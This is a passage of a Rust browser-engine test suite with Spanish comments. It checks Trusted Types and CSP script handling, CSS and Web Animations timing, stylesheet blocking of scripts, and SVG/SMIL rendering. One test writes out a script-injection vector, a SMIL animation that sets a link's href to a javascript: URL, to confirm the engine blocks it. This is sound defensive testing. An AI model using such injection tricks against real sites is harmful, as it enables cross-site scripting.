           parsedSvg: () => { const s = document.querySelector('svg script'); s.remove(); s.removeAttribute('type'); return s; },
         };
         window.out = [];
         for (const k in cases) {
           window.ran = 0;
           const made = document.createElement('script');
           document.body.appendChild(cases[k](made) || made);
           out.push(k + ' ' + ran);
         }
         const svg = document.createElementNS('http://www.w3.org/2000/svg', 'script');
         window.ran = 0; svg.textContent = 'window.ran++'; document.body.appendChild(svg); out.push('svg ' + ran);
         </script>";
    let mut t = Test::scripted();
    t.load(script);
    t.settle();
    assert_eq!(t.js("out.join()"), "text 1,textContent 1,innerText 1,clone 0,textNode 0,nodeTextContent 0,appended 0,parsed 1,parsedSvg 1,svg 0");
    // Con politica `default`, lo suelto pasa por ella (y corre lo que devuelva).
    let mut t = Test::scripted();
    t.load(&script.replace(
        "const code =",
        "window.sinks = []; trustedTypes.createPolicy('default', { createScript: (s, t, sink) => { sinks.push(sink); return 'window.ran += 10'; } }); const code =",
    ));
    t.settle();
    assert_eq!(t.js("out.join()"), "text 1,textContent 1,innerText 1,clone 10,textNode 10,nodeTextContent 10,appended 10,parsed 1,parsedSvg 1,svg 10");
    assert_eq!(t.js("sinks.join()"), "HTMLScriptElement text,HTMLScriptElement text,HTMLScriptElement text,HTMLScriptElement text,SVGScriptElement text");
}

/// `'trusted-types-eval'` deja `eval` de un `TrustedScript` solo donde Trusted Types se exige.
#[test]
fn trusted_types_eval_solo_vale_con_la_exigencia() {
    let script = "<!DOCTYPE html><script>const p = trustedTypes.createPolicy('p', { createScript: s => s });
         window.out = [() => eval(p.createScript('1')), () => eval('1')].map(f => { try { f(); return 'ran'; } catch (e) { return e.name; } }).join();</script>";
    for (policy, out) in [
        ("script-src 'unsafe-inline' 'trusted-types-eval'; require-trusted-types-for 'script'", "ran,EvalError"),
        ("script-src 'unsafe-inline' 'trusted-types-eval'", "EvalError,EvalError"),
        ("script-src 'unsafe-inline'; require-trusted-types-for 'script'", "EvalError,EvalError"),
        ("script-src 'unsafe-inline' 'unsafe-eval'; require-trusted-types-for 'script'", "ran,EvalError"),
    ] {
        let mut t = Test::scripted();
        t.headers = vec![("Content-Security-Policy".into(), policy.into())];
        t.load(script);
        t.settle();
        assert_eq!(t.js("out"), out, "{policy}");
    }
}

/// `getAnimations()` da las de CSS: en su orden, el mismo objeto cada vez, y un script las para,
/// las mueve y las termina.
#[test]
fn css_animations_and_transitions_are_driven_from_scripts() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>@keyframes ver{from{opacity:.2}to{opacity:.8}}
         #d{animation:ver 100s linear;transition:width 100s linear;width:10px} #d.a{width:110px}
         #d::after{content:'';display:block;animation:ver 100s}</style><div id=d></div>
         <script>var d = document.getElementById('d'), log = [];
         for (const k of ['animationend', 'animationcancel', 'transitionend']) d.addEventListener(k, e => log.push(e.type + e.pseudoElement));
         var label = a => a.constructor.name + ':' + (a.animationName || a.transitionProperty) + (a.effect.pseudoElement || '');
         var names = o => d.getAnimations(o).map(label).join();</script>",
    );
    t.tick(20);
    t.js("d.className = 'a'");
    assert_eq!(t.js("names()"), "CSSTransition:width,CSSAnimation:ver");
    assert_eq!(t.js("names({ subtree: true })"), "CSSTransition:width,CSSAnimation:ver,CSSAnimation:ver::after");
    assert_eq!(t.js("String(document.getAnimations().length)"), "3");
    assert_eq!(t.js("var [tr, an] = d.getAnimations(); String(tr === d.getAnimations()[0] && an === d.getAnimations()[1])"), "true");
    assert_eq!(t.js("var k = an.effect.getKeyframes(); k.map(f => [f.computedOffset, f.opacity, f.easing].join()).join(' ')"), "0,0.2,linear 1,0.8,linear");
    assert_eq!(
        t.js("var g = tr.effect.getTiming(); [g.duration, g.easing, g.fill, tr.effect.getKeyframes().map(f => f.width).join()].join(' ')"),
        "100000 linear backwards 10px,110px"
    );

    // Parada por el script, `animation-play-state` ya no la mueve.
    t.js("an.pause(); an.currentTime = 50000");
    assert_eq!(t.js("getComputedStyle(d).opacity"), "0.5");
    t.js("d.style.animationPlayState = 'running'");
    assert_eq!(t.js("an.playState"), "paused");

    t.js("var done = []; tr.finished.then(() => done.push('tr')); an.finished.then(() => done.push('an')); tr.finish()");
    assert_eq!(t.js("getComputedStyle(d).width"), "110px");
    t.tick(20).tick(20);
    assert_eq!(t.js("[done.join(), tr.playState, names(), log.join()].join(' ')"), "tr finished CSSAnimation:ver transitionend");
    t.js("an.finish()");
    t.tick(20).tick(20);
    assert_eq!(t.js("[done.join(), an.playState, names(), log.join()].join(' ')"), "tr,an finished  transitionend,animationend");

    // Las de un pseudoelemento, con `Element.animate()` y quitando su regla.
    t.js("var x = d.animate([{ height: '5px' }, { height: '5px' }], { duration: 100000, pseudoElement: ':after' })");
    assert_eq!(t.js("x.effect.pseudoElement + ' ' + getComputedStyle(d, '::after').height"), "::after 5px");
    assert_eq!(t.js("try { d.animate([], { pseudoElement: 'after' }) } catch (e) { e.name }"), "SyntaxError");
    t.js("var p = d.getAnimations({ subtree: true }).find(a => a.animationName && a.effect.pseudoElement), gone = ''; p.finished.catch(e => gone = e.name); p.cancel()");
    t.tick(20).tick(20);
    assert_eq!(
        t.js("[gone, p.playState, names({ subtree: true }), log.at(-1)].join(' ')"),
        "AbortError idle Animation:undefined::after animationcancel::after"
    );
    // Lo que el estilo deja de pedir se cancela.
    t.js("d.style.animation = 'none'; d.getAnimations(); d.style.animation = 'ver 100s'; var q = d.getAnimations()[0]; d.style.animation = 'none'");
    assert_eq!(t.js("q.playState"), "idle");
}

/// Lo que las animaciones dicen del tiempo cae en la rejilla de `performance.now()` aunque el
/// reloj avance mucho mas fino: ni leyendo posiciones ni restando las de dos tareas sale otro.
#[test]
fn animation_times_are_as_coarse_as_performance_now() {
    // Pasos por milisegundo de la rejilla: 0,1 ms; aislado, 0,005 ms.
    for (isolated, per_ms) in [(false, 10), (true, 200)] {
        check_time_grid(isolated, per_ms);
    }
}

fn check_time_grid(isolated: bool, per_ms: u32) {
    let mut t = Test::scripted();
    t.script.as_mut().unwrap().cross_origin_isolated = isolated;
    t.page.set_manual_clock_step(std::time::Duration::from_micros(37));
    t.load(
        "<!DOCTYPE html><style>@keyframes fade { from { opacity: 0 } to { opacity: 1 } }
         #a { animation: fade 1s linear; } #b { opacity: 0; transition: opacity 1s linear; }</style>
         <div id=a>a</div><div id=b>b</div>
         <script>window.seen = [];
         a.addEventListener('animationcancel', e => seen.push(e.elapsedTime * 1000));
         b.addEventListener('transitioncancel', e => seen.push(e.elapsedTime * 1000));</script>",
    );
    t.js("getComputedStyle(b).opacity; b.style.opacity = 1; getComputedStyle(b).opacity; 0");
    for ms in 0..8 {
        t.tick(13 + ms);
        t.js("for (const e of [a, b]) { const x = e.getAnimations()[0];
                seen.push(x.currentTime, x.startTime, +getComputedStyle(e).opacity * 1000); } 0");
        t.tick(1);
        t.js("{ const s = a.animate({ width: ['1px', '2px'] }, 1000); seen.push(a.getAnimations()[1].startTime ?? 0);
              s.pause(); seen.push(s.currentTime, document.timeline.currentTime); s.cancel(); } 0");
    }
    t.js("a.style.animation = 'none'; b.style.transition = 'none'; getComputedStyle(a).opacity; getComputedStyle(b).opacity; 0");
    t.tick(16);
    t.tick(16);
    // En la rejilla; el margen es el de `f32`, en el que se guardan los segundos.
    let off = format!("seen.length > 60 && seen.filter(x => Math.abs(x * {per_ms} - Math.round(x * {per_ms})) > 0.02).join(' ')");
    assert_eq!(t.js(&off), "", "aislado: {isolated}");
    // La rejilla es la del documento: aislado, mas fina que la de los demas.
    assert_eq!(t.js("String(seen.some(x => Math.abs(x * 10 - Math.round(x * 10)) > 0.02))"), isolated.to_string());
}

/// Como Chrome: un script del analizador espera a las hojas que tiene delante, y tambien los
/// diferidos; lo que pone un script o no aplica a esta pantalla no frena a nadie.
#[test]
fn parser_scripts_wait_for_the_stylesheets_before_them() {
    let mut t = Test::scripted();
    let color = "#p { color: rgb(0, 128, 0) }";
    t.resource("https://example.test/dir/s.css", "text/css", color);
    t.resource("https://example.test/dir/x.js", "text/javascript", "log.push('externo ' + color())");
    t.resource("https://example.test/dir/d.js", "text/javascript", "log.push('diferido ' + color())");
    t.host.stalled.push("https://example.test/dir/s.css".into());
    t.host.stalled.push("https://example.test/dir/print.css".into());
    t.load_pending(
        "<!DOCTYPE html><p id=p>p</p><script>var log = []; var color = () => getComputedStyle(document.getElementById('p')).color;
         document.addEventListener('DOMContentLoaded', () => log.push('listo ' + color()));</script>
         <link rel=stylesheet media=print href=print.css><link rel='alternate stylesheet' href=print.css>
         <script>log.push('sin espera');
         const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = 's.css'; document.head.appendChild(l);</script>
         <script>log.push('tampoco')</script><script defer src=d.js></script>
         <link rel=stylesheet href=s.css><script type=application/json>{}</script>
         <script>log.push('escrito ' + color())</script><b id=after></b><script src=x.js></script>",
    );
    assert_eq!(t.js("log.join() + ' ' + document.getElementById('after')"), "sin espera,tampoco null");
    t.unstall();
    t.settle();
    let green = "rgb(0, 128, 0)";
    assert_eq!(t.js("log.join(';')"), format!("sin espera;tampoco;escrito {green};externo {green};diferido {green};listo {green}"));
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

#[test]
fn a_pending_stylesheet_with_no_script_after_it_delays_nothing() {
    let mut t = Test::scripted();
    t.host.stalled.push("https://example.test/dir/s.css".into());
    t.load_pending(
        "<!DOCTYPE html><script>var log = []; document.addEventListener('DOMContentLoaded', () => log.push('listo'));</script>
         <link rel=stylesheet href=s.css><p>p</p><script async type=module></script>",
    );
    assert_eq!(t.js("log.join()"), "listo");
    // Una hoja que falla tampoco deja a nadie esperando.
    t.load_pending("<!DOCTYPE html><link rel=stylesheet href=no.css><script>var ran = 1</script>");
    assert_eq!(t.js("ran"), "1");
}

/// Lo que puede hacer un temporizador mientras un script escrito espera a la hoja de delante.
fn held_script_page(timer: &str) -> Test {
    let mut t = Test::scripted();
    t.host.stalled.push("https://example.test/dir/s.css".into());
    t.load_pending(&format!(
        "<!DOCTYPE html><script>var log = []; setTimeout(() => {{ {timer} }}, 20);
         document.addEventListener('DOMContentLoaded', () => log.push('listo'));</script>
         <link id=l rel=stylesheet href=s.css><script id=s>log.push('retenido')</script><p id=p>p</p><script>log.push('sigue')</script>"
    ));
    assert_eq!(t.js("log.join() + ' ' + document.getElementById('p')"), " null");
    t.tick(30);
    t
}

#[test]
fn removing_the_awaited_stylesheet_releases_the_held_script() {
    let mut t = held_script_page("document.getElementById('l').remove()");
    t.tick(0);
    // Sin que la hoja haya llegado.
    assert_eq!(t.js("log.join()"), "retenido,sigue,listo");
    // Su peticion sigue en marcha y `load` la espera.
    t.unstall();
    t.settle();
    assert_eq!(t.js("document.readyState"), "complete");
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

#[test]
fn a_held_script_that_is_removed_does_not_run_and_parsing_goes_on() {
    let mut t = held_script_page("document.getElementById('s').remove()");
    t.page.collect_garbage();
    // Nodos nuevos, que pueden ocupar el sitio del que se quito.
    t.js("for (let i = 0; i < 50; i++) document.head.append(document.createElement('script'))");
    assert_eq!(t.js("log.join()"), "");
    t.unstall();
    t.settle();
    assert_eq!(t.js("log.join() + ' ' + document.readyState + ' ' + document.querySelectorAll('script').length"), "sigue,listo complete 52");
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

#[test]
fn document_open_while_a_script_is_held_leaves_nothing_pending() {
    // Con el analisis de la red en marcha `open` aun no hace nada (ver `written.rs`).
    let mut t = held_script_page("document.open()");
    t.unstall();
    t.settle();
    assert_eq!(t.js("log.join() + ' ' + document.readyState"), "retenido,sigue,listo complete");
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

/// `event.animation` es la `CSSAnimation` o `CSSTransition` de la que avisa el evento: la misma que
/// da `getAnimations()`, se haya pedido antes o no, tambien cuando ya no existe.
#[test]
fn animation_events_give_their_animation() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>@keyframes fade { from { opacity: 0 } }
         #a { animation: fade 50ms; } #b { opacity: 0; transition: opacity 50ms; } #c { animation: fade 1s; }</style>
         <div id=a></div><div id=b></div><div id=c></div>
         <script>window.seen = []; window.kept = {};
         const name = (e, x) => e.type + ':' + (x === null ? null : x.constructor.name + ':' + x.playState + ':' + (x.animationName ?? x.transitionProperty));
         for (const type of ['animationstart', 'animationend', 'animationcancel', 'transitionrun', 'transitionend', 'transitioncancel'])
           document.addEventListener(type, e => {
             const x = e.animation;
             seen.push(name(e, x));
             if (x !== e.animation || (kept[e.target.id] ??= x) !== x) seen.push('otra en ' + e.type);
             if (x.effect.target !== e.target) seen.push('otro elemento en ' + e.type);
           });
         </script>",
    );
    t.tick(16);
    // La de `c`, pedida antes de su evento de cancelacion.
    t.js("window.own = c.getAnimations()[0]; getComputedStyle(b).opacity; b.style.opacity = 1; getComputedStyle(b).opacity; 0");
    for _ in 0..8 {
        t.tick(16);
    }
    t.js("c.style.animation = 'none'; getComputedStyle(c).opacity; 0");
    t.tick(16);
    t.tick(16);
    assert_eq!(t.js("seen.filter(s => s.startsWith('otr')).join()"), "");
    assert_eq!(t.js("String(kept.c === own)"), "true");
    let mut seen: Vec<String> = t.js("seen.join(' ')").split(' ').map(str::to_string).collect();
    seen.sort();
    assert_eq!(
        seen,
        [
            "animationcancel:CSSAnimation:idle:fade",
            "animationend:CSSAnimation:finished:fade",
            "animationstart:CSSAnimation:running:fade",
            "animationstart:CSSAnimation:running:fade",
            "transitionend:CSSTransition:finished:opacity",
            "transitionrun:CSSTransition:running:opacity",
        ]
    );
    // Los que crea la pagina guardan lo que les dio, y sin nada, null.
    assert_eq!(t.js("String(new AnimationEvent('x').animation) + String(new TransitionEvent('x', { animation: own }).animation === own)"), "nulltrue");
}

#[test]
fn transform_box_chooses_the_box_of_a_css_element() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>body { margin: 0 } div { width: 20px; height: 20px; border-left: 20px solid; transform-origin: 0 0 }</style>\
         <div id=a style='transform-box: content-box; transform: scale(0.5)'></div>\
         <div id=b style='transform: scale(0.5)'></div>\
         <div id=c style='transform-box: fill-box; transform: translateX(50%)'></div>",
    );
    assert_eq!(t.js("[a, b].map(e => e.getBoundingClientRect().x + ' ' + e.getBoundingClientRect().width).join()"), "10 20,0 20");
    assert_eq!(t.js("getComputedStyle(c).transform"), "matrix(1, 0, 0, 1, 10, 0)");
}

#[test]
fn the_page_clock_and_the_date_agree_however_late_the_document_starts() {
    let mut t = Test::scripted();
    t.system_clock();
    // El navegador anoto el principio de la navegacion hace cinco segundos; el documento empieza ahora.
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as f64;
    t.script.as_mut().unwrap().time_origin_ms = now - 5000.0;
    // Sin `load`, que pone el reloj manual.
    let script = t.script.clone();
    t.page.load_document(&mut t.host, &common::head("https://example.test/", "text/html"), script);
    let html =
        "<!DOCTYPE html><script>const a = performance.now(), d = Date.now() - performance.timeOrigin, b = performance.now(); window.r = [a, d, b];</script>";
    t.page.document_data(&mut t.host, html.as_bytes());
    t.page.document_end(&mut t.host, false);
    // La fecha se lee entre las dos lecturas del reloj: tarde lo que tarde la maquina, cae entre ellas.
    assert_eq!(t.js("r[0] >= 5000 && r[0] - 2 <= r[1] && r[1] <= r[2] + 2 || r.join()"), "true");
}

#[test]
fn an_easing_keyword_without_a_property_is_not_taken_as_the_property() {
    let mut t = Test::scripted();
    t.load("<div id=d></div>");
    for (declared, expected) in [
        ("transition: .3s ease", "all 0.3s ease 0s"),
        ("transition: linear 2s 1s", "all 2s linear 1s"),
        ("transition: ease 1s width", "width 1s ease 0s"),
        ("transition: none", "none 0s ease 0s"),
    ] {
        let read = t.js(&format!(
            "d.style.cssText = '{declared}'; var c = getComputedStyle(d); [c.transitionProperty, c.transitionDuration, c.transitionTimingFunction, c.transitionDelay].join(' ')"
        ));
        assert_eq!(read, expected, "{declared}");
    }
}

/// Como en Chrome y Firefox, un `<img>` sin `alt` que no tiene nada que cargar no ocupa: el icono
/// de 16x16 es solo del que se intento cargar y fallo o se rechazo.
#[test]
fn images_with_nothing_to_load_take_no_room() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><div id=c></div>");
    let sizes = "[...c.querySelectorAll('img')].map(i => i.width + 'x' + i.height).join(' ')";
    // En la misma tanda que las pone no se sabe de ninguna que este rota.
    let now = t.js(&format!(
        "c.innerHTML = '<img><img src=\"\"><img srcset=\"\"><img width=40><img src=\"http://[\"><img src=\"data:image/png;base64,AAAA\">'; {sizes}"
    ));
    assert_eq!(now, "0x0 0x0 0x0 40x0 0x0 0x0");
    t.settle();
    assert_eq!(t.js(sizes), "0x0 0x0 0x0 40x0 16x16 16x16");
}

/// `Helvetica` y `Courier` en CSS usan las fuentes de Windows que Chrome pone en su lugar;
/// `local()` no las encuentra por esos nombres y `document.fonts.check` las da por listas.
#[test]
fn css_font_names_that_windows_serves_with_another_family() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><span id=s style='font-size:100px'>mmmiiiWQ@</span>");
    t.js("const width = f => { s.style.fontFamily = f + ', Verdana'; return s.offsetWidth }");
    assert_eq!(
        t.js("[width('Helvetica') === width('Arial'), width('courier') === width('\\'Courier New\\''), width('Arial') !== width('Verdana')].join()"),
        "true,true,true"
    );
    assert_eq!(t.js("document.fonts.check('12px Helvetica')"), "true");
    t.js("window.read = ''; new FontFace('h', 'local(\\'Helvetica\\')').load().then(() => read = 'loaded', e => read = e.name)");
    t.settle();
    assert_eq!(t.js("read"), "NetworkError");
}

/// Como en Chrome: hasta el fotograma siguiente a `play()` o `pause()` una animacion esta
/// pendiente, sin `startTime` (salvo al pausar, que conserva el que tenia) y con `ready` sin cumplir.
#[test]
fn animations_are_pending_until_the_next_frame() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>.k { animation: k 10s } @keyframes k { to { opacity: 0 } }</style><div id=d></div><div id=e></div>");
    t.js("window.log = [];
        window.s = a => [a.playState, a.pending, a.startTime === null ? 'null' : 'num'].join(' ');
        window.anim = () => d.animate({ opacity: [0, 1] }, 10000);
        window.a = anim(); e.className = 'k'; window.c = e.getAnimations()[0];
        log.push(s(a), s(c));
        a.ready.then(x => log.push('ready ' + (x === a) + ' ' + s(a)));
        c.ready.then(() => log.push('css ' + s(c)));");
    frames(&mut t);
    assert_eq!(t.js("log.join()"), "running true null,running true null,ready true running false num,css running false num");
    t.js("log = []; const done = a.ready; a.pause(); log.push(s(a) + ' ' + (a.ready === done)); a.ready.then(() => log.push(s(a)));");
    frames(&mut t);
    assert_eq!(t.js("log.join()"), "paused true num false,paused false null");
    t.js("log = []; a.play(); log.push(s(a)); a.ready.then(() => log.push(s(a)));");
    frames(&mut t);
    assert_eq!(t.js("log.join()"), "running true null,running false num");
    // `cancel()` rechaza el `ready` pendiente; fijar `startTime` o `finish()` la dan por hecha.
    t.js("log = [];
        const b = anim(); b.ready.catch(x => log.push(x.name)); b.cancel(); log.push(s(b));
        const f = anim(); f.startTime = document.timeline.currentTime; log.push(s(f));
        const g = anim(); g.finish(); log.push(s(g));
        const h = anim(); h.pause(); log.push(s(h));
        const i = anim(); i.currentTime = 500; log.push(s(i));
        a.updatePlaybackRate(2); log.push(s(a) + ' ' + a.playbackRate);
        a.ready.then(() => log.push('rate ' + a.playbackRate));");
    frames(&mut t);
    assert_eq!(
        t.js("log.join()"),
        "idle false null,running false num,finished false num,paused true null,running true null,running true num 1,AbortError,rate 2"
    );
}

/// Las animaciones SMIL mueven lo pintado, la geometria y la punteria; las hojas no les ganan; lo
/// que se usa desde otro `<svg>` tambien cambia; y solo se rehace el `<svg>` que se anima.
#[test]
fn svg_smil_animations_move_what_is_painted() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>rect{fill:blue}</style><body style='margin:0'>\
         <svg width=100 height=20 style='display:block'><rect id=r width=10 height=10>\
         <animate attributeName=x from=0 to=80 dur=4s fill=freeze /><set attributeName=fill to=lime begin=1s /></rect></svg>\
         <svg width=100 height=20 style='display:block'><rect width=10 height=10 /></svg>\
         <svg style='display:none'><symbol id=s><rect width=10 height=10><animateTransform attributeName=transform \
         type=translate from=0 to=40 dur=4s fill=freeze /></rect></symbol></svg>\
         <svg width=100 height=20 style='display:block'><use href='#s' /><use href='#seen' y=10 /></svg>\
         <svg width=100 height=10 style='display:block'><rect id=seen width=10 height=10><set attributeName=width to=40 begin=1s /></rect></svg>",
    );
    let at = |t: &mut Test, x: u32, y: u32| {
        let list = t.paint();
        pixel(&raster(&list, 100, 60), 100, x, y)
    };
    assert_eq!(at(&mut t, 5, 5), (0, 0, 255));
    assert_eq!(at(&mut t, 5, 45), (0, 0, 255));
    t.tick(2000);
    assert_eq!((at(&mut t, 45, 5), at(&mut t, 5, 5)), ((0, 255, 0), (255, 255, 255)));
    assert_eq!((at(&mut t, 25, 45), at(&mut t, 5, 45)), ((0, 0, 255), (255, 255, 255)));
    // El `<use>` de una forma de otro `<svg>` cambia con ella.
    assert_eq!(at(&mut t, 30, 55), (0, 0, 255));
    assert_eq!(t.js("[r.getBoundingClientRect().x, r.getBBox().x, document.elementFromPoint(45, 5).id, r.getAttribute('x')].join()"), "40,40,r,");
    // Cada fotograma rehace el que se anima y el que repite el simbolo, no los otros dos.
    let converted = t.page.svg_conversions();
    t.tick(100);
    t.paint();
    assert_eq!(t.page.svg_conversions() - converted, 2);
    // Acabadas, no se vuelve a calcular nada.
    t.tick(3000);
    assert_eq!(at(&mut t, 85, 5), (0, 255, 0));
    let samples = t.page.smil_samples();
    for _ in 0..5 {
        t.tick(500);
    }
    assert_eq!(t.page.smil_samples(), samples);
    // Un `<svg>` puesto despues empieza a contar al insertarse, y al quitar la animacion vuelve lo
    // que habia.
    t.js("document.body.insertAdjacentHTML('beforeend', '<svg width=\"100\" height=\"20\"><rect id=\"late\" width=\"10\" height=\"10\"><animate attributeName=\"x\" from=\"0\" to=\"80\" dur=\"4s\"></animate></rect></svg>'); 0");
    let x = "Math.round(late.getBoundingClientRect().x - late.ownerSVGElement.getBoundingClientRect().x)";
    t.tick(10);
    t.paint();
    t.tick(1000);
    assert_eq!(t.js(x), "20");
    t.js("late.innerHTML = ''; 0");
    t.tick(10);
    assert_eq!(t.js(x), "0");
}

/// Sin animaciones no se calcula nada, y con ellas tampoco fuera de la vista, con la pestana oculta
/// o mientras no toca.
#[test]
fn svg_smil_costs_nothing_until_it_shows() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><svg width=100 height=20><rect width=10 height=10 /></svg>");
    for _ in 0..5 {
        t.tick(100);
    }
    assert_eq!(t.page.smil_samples(), 0);
    let spin = "<svg width=20 height=20 style='display:block'><rect width=10 height=10><animate attributeName=x from=0 to=10 dur=1s repeatCount=indefinite /></rect></svg>";
    let quiet = |t: &mut Test| {
        let before = t.page.smil_samples();
        for _ in 0..5 {
            t.tick(100);
        }
        t.page.smil_samples() - before
    };
    t.load(&format!("<!DOCTYPE html><body style='margin:0'><div style='height:9000px'></div>{spin}"));
    t.paint();
    assert_eq!(quiet(&mut t), 0);
    t.load(&format!("<!DOCTYPE html><body style='margin:0'><div style='display:none'>{spin}</div>"));
    t.paint();
    assert_eq!(quiet(&mut t), 0);
    t.load(&format!("<!DOCTYPE html><body style='margin:0'>{spin}"));
    t.paint();
    assert!(quiet(&mut t) >= 5);
    t.page.set_visible(&mut t.host, false);
    assert_eq!(quiet(&mut t), 0);
    t.page.set_visible(&mut t.host, true);
    assert!(quiet(&mut t) > 0);
    // Una que empieza mas tarde espera sin fotogramas.
    t.load("<!DOCTYPE html><body style='margin:0'><svg width=20 height=20><rect id=r width=10 height=10><set attributeName=x to=5 begin=10s /></rect></svg>");
    t.paint();
    assert_eq!(quiet(&mut t), 0);
    t.tick(10_000);
    assert_eq!(t.js("r.getBoundingClientRect().x - r.ownerSVGElement.getBoundingClientRect().x"), "5");
}

/// Un enlace animado sigue el `href` del documento: lo que la animacion le pone, `javascript:`
/// incluido, no se navega ni se ejecuta, tampoco si llego por `setHTML`.
#[test]
fn svg_smil_cannot_make_a_link_run_script() {
    let link = "<svg width=40 height=40 style=display:block><a href=#here><set attributeName=href to=javascript:window.hit=1 />\
                <rect width=40 height=40 /></a></svg>";
    let mut t = Test::scripted();
    for set in ["box.innerHTML = markup", "box.setHTML(markup)"] {
        t.load("<!DOCTYPE html><body style='margin:0'><div id=box></div>");
        t.js(&format!("var markup = '{link}'; {set}; 0"));
        t.tick(10);
        t.paint();
        t.tick(100);
        t.click(20, 20).tick(10);
        assert_eq!(t.js("[location.hash, window.hit].join()"), "#here,", "{set}");
    }
}

/// Un `<svg>` con mas referencias de las que se siguen se vuelve a convertir si cambia el documento,
/// pero no en cada pintado.
#[test]
fn an_svg_with_hundreds_of_references_is_not_converted_on_every_paint() {
    let mut t = Test::scripted();
    let shapes: String = (0..300).map(|i| format!("<rect id=s{i} width=10 height=10 fill=red />")).collect();
    let uses: String = (0..300).map(|i| format!("<use href='#s{i}' />")).collect();
    t.load(&format!("<!DOCTYPE html><body style='margin:0;height:3000px'><svg width=100 height=100><defs>{shapes}</defs>{uses}</svg><p id=p>x"));
    t.paint();
    let first = t.page.svg_conversions();
    for y in [1, 2, 3] {
        t.js(&format!("scrollTo(0, {y}); 0"));
        t.paint();
    }
    assert_eq!(t.page.svg_conversions(), first);
    t.js("s299.setAttribute('fill', 'blue'); 0");
    let shown = raster(&t.paint(), 100, 40);
    assert_eq!(pixel(&shown, 100, 5, 2), (0, 0, 255));
    assert_eq!(t.page.svg_conversions(), first + 1);
}

/// Un cambio solo vuelve a convertir los `<svg>` que dependen de el: el suyo, los que citan con
/// `url()` o `<use>` lo que cambio y los que heredan un estilo. Los demas, y los que quedan fuera de
/// la vista, no; y lo pintado es lo mismo.
#[test]
fn a_change_converts_only_the_svgs_that_depend_on_it() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0;color:blue;height:3000px'><style>svg{display:block}.g rect{fill:lime}</style>\
         <svg width=100 height=10><rect id=moving width=10 height=10 fill=red /></svg>\
         <svg width=100 height=10><rect width=10 height=10 fill=currentColor /></svg>\
         <svg width=100 height=10><use href='#shape' /></svg>\
         <div id=holder><svg width=100 height=10><rect width=10 height=10 /></svg></div>\
         <svg width=0 height=0><symbol id=shape><rect id=inner width=10 height=10 fill=black /></symbol></svg>\
         <div style='height:2000px'></div><svg width=100 height=10><rect id=far width=10 height=10 fill=red /></svg>\
         <div id=text>texto</div>",
    );
    let at = |t: &mut Test, x: u32, y: u32| pixel(&raster(&t.paint(), 100, 40), 100, x, y);
    assert_eq!([at(&mut t, 5, 5), at(&mut t, 5, 15), at(&mut t, 5, 25)], [(255, 0, 0), (0, 0, 255), (0, 0, 0)]);
    let converted = t.page.svg_conversions();
    let laid = t.page.boxes_laid_out();
    let since = |t: &mut Test, from: u64| {
        t.paint();
        t.page.svg_conversions() - from
    };

    // Lo de dentro de uno: solo ese, sin colocar nada.
    t.js("moving.setAttribute('transform', 'translate(20 0)'); moving.setAttribute('opacity', '1'); 0");
    assert_eq!(since(&mut t, converted), 1);
    assert_eq!([at(&mut t, 5, 5), at(&mut t, 25, 5)], [(255, 255, 255), (255, 0, 0)]);
    assert_eq!(t.page.boxes_laid_out(), laid);
    // Un cambio en otra parte del documento: ninguno.
    t.js("text.textContent = 'otro'; text.title = 'x'; 0");
    assert_eq!(since(&mut t, converted), 1);
    // Lo citado con `<use>`: el que lo cita.
    t.js("inner.setAttribute('fill', 'red'); 0");
    assert_eq!(since(&mut t, converted), 2);
    assert_eq!(at(&mut t, 5, 25), (255, 0, 0));
    // Un estilo heredado de fuera: los que cambian de estilo (el que usa `currentColor` y los demas
    // que lo heredan).
    t.js("holder.className = 'g'; 0");
    assert_eq!(since(&mut t, converted), 3);
    assert_eq!(at(&mut t, 5, 35), (0, 255, 0));
    // Un `id` que pasa a ser de otro.
    t.js("shape.id = 'gone'; 0");
    since(&mut t, converted);
    assert_eq!(at(&mut t, 5, 25), (255, 255, 255));
    // Fuera de la vista no se convierte hasta que vuelve.
    let converted = t.page.svg_conversions();
    t.js("far.setAttribute('fill', 'blue'); 0");
    assert_eq!(since(&mut t, converted), 0);
    t.js("scrollTo(0, 2040); 0");
    assert_eq!(since(&mut t, converted), 1);
    assert_eq!(at(&mut t, 5, 5), (0, 0, 255));
}
